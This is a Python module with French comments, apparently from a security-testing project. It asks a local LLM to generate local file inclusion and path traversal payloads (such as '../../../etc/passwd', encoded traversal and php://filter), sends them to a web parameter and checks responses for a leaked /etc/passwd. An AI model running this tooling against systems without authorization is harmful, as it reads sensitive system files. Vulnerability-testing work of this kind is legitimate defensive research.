"""
Module de detection agentique d'inclusion de fichier local / path traversal.

Meme principe que agent_generic_sqli.py (LLM genere les payloads, pas de liste
fermee codee en dur), mais technique d'exploitation differente : manipulation
de chemin de fichier au lieu de manipulation de requete SQL.

Difference avec agent_generic_sqli.py : l'oracle ne compare pas baseline vs
injection (une seule evidence suffit a juger), parce que le succes se definit
par le contenu revele (structure /etc/passwd), pas par un ecart quantitatif.
Reutilise directement _oracle_passwd_leak deja ecrit et valide sur Metabase,
Grafana et Nexus (batch_eval.py, v10_agent) : meme condition structurelle,
meme classe de preuve (fuite de fichier systeme), technique d'acces differente.

Usage manuel :
    python3 agent_generic_lfi.py "http://localhost:8899/vulnerabilities/fi/?page=include.php" \
        --cookie-file /tmp/dvwa_cookies.txt --param page
"""
import argparse
import re
import sys
import urllib.parse
import requests
import llm_backend as _llm
import os
OLLAMA_URL = os.environ.get("LLM_BASE_URL", "http://localhost:11434").rstrip("/") + "/api/generate"
MODEL = "qwen2.5:7b"
TEMPERATURE = 0.0


def _oracle_passwd_leak(ev: str) -> bool:
    """Identique a celle de batch_eval.py (v10_agent) : structure, pas sous-chaine."""
    if not re.search(r'root:x:0:0:', ev):
        return False
    lignes_passwd = re.findall(
        r'^[a-z_][a-z0-9_-]*:[^:]*:\d+:\d+:[^:]*:[^:]*:[^:]*$',
        ev, re.MULTILINE)
    return len(lignes_passwd) >= 3


def _call_llm(prompt: str) -> str:
    resp = _llm.post(OLLAMA_URL, json={
        "model": MODEL,
        "prompt": prompt,
        "temperature": TEMPERATURE,
        "stream": False,
    }, timeout=60)
    resp.raise_for_status()
    return resp.json().get("response", "")


def _generate_payloads(param: str, baseline_evidence: str, n: int = 5) -> list[str]:
    prompt = f"""Tu es un testeur de securite web. Le parametre '{param}' d'une
application web est peut-etre vulnerable a l'inclusion de fichier local (LFI)
ou au path traversal, permettant de lire des fichiers systeme comme /etc/passwd.

Voici la reponse HTTP normale (baseline) pour ce parametre avec une valeur
legitime :
---
{baseline_evidence[:500]}
---

Propose {n} payloads de path traversal / LFI differents a essayer, qui
pourraient reveler le contenu de /etc/passwd ou d'un fichier systeme sensible
(ex: traversee relative ../../../, chemin absolu, encodage %2e%2e%2f, wrapper
PHP comme php://filter). Ne te limite pas a ces exemples si tu as une
meilleure idee adaptee au contexte observe.

IMPORTANT : reponds UNIQUEMENT avec un payload par ligne, precede du prefixe
exact "PAYLOAD: " (sans guillemets, sans numerotation, sans texte autour).
Exemple de format attendu :
PAYLOAD: ../../../../../../etc/passwd
PAYLOAD: ....//....//....//etc/passwd
"""

    raw = _call_llm(prompt)
    payloads = []
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("PAYLOAD:"):
            payload = line[len("PAYLOAD:"):].strip()
            if payload:
                payloads.append(payload)
    if not payloads:
        print(f"[generic_lfi] aucun payload extrait de la reponse LLM brute: {raw[:300]!r}", file=sys.stderr)
    return payloads[:n]


def _fetch(url: str, param: str, value: str, cookies: dict) -> str:
    parsed = urllib.parse.urlparse(url)
    qs = dict(urllib.parse.parse_qsl(parsed.query))
    qs[param] = value
    new_qs = urllib.parse.urlencode(qs, safe='/.')
    full_url = urllib.parse.urlunparse(parsed._replace(query=new_qs))
    r = requests.get(full_url, cookies=cookies, timeout=15)
    return r.text


def test_generic_lfi(url: str, param: str, cookies: dict, n_payloads: int = 5) -> dict:
    parsed = urllib.parse.urlparse(url)
    qs = dict(urllib.parse.parse_qsl(parsed.query))
    baseline_value = qs.get(param, "include.php")

    ev_baseline = _fetch(url, param, baseline_value, cookies)
    payloads = _generate_payloads(param, ev_baseline, n=n_payloads)

    if not payloads:
        return {"success": False, "reason": "aucun payload genere par le LLM",
                "param": param, "payloads_tried": []}

    attempts = []
    for payload in payloads:
        ev_injected = _fetch(url, param, payload, cookies)
        success = _oracle_passwd_leak(ev_injected)
        attempts.append({
            "payload": payload,
            "oracle_passwd_leak": success,
            "success": success,
            "evidence_excerpt": ev_injected[:300],
        })
        if success:
            break

    overall_success = any(a["success"] for a in attempts)
    return {
        "success": overall_success,
        "param": param,
        "payloads_tried": attempts,
        "winning_payload": next((a["payload"] for a in attempts if a["success"]), None),
    }


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--param", required=True)
    ap.add_argument("--cookie-file")
    ap.add_argument("--n", type=int, default=5)
    args = ap.parse_args()

    cookies = {}
    if args.cookie_file:
        with open(args.cookie_file) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split("\t")
                if len(parts) >= 7:
                    cookies[parts[5]] = parts[6]

    import json
    result = test_generic_lfi(args.url, args.param, cookies, n_payloads=args.n)
    print(json.dumps(result, indent=2, ensure_ascii=False))
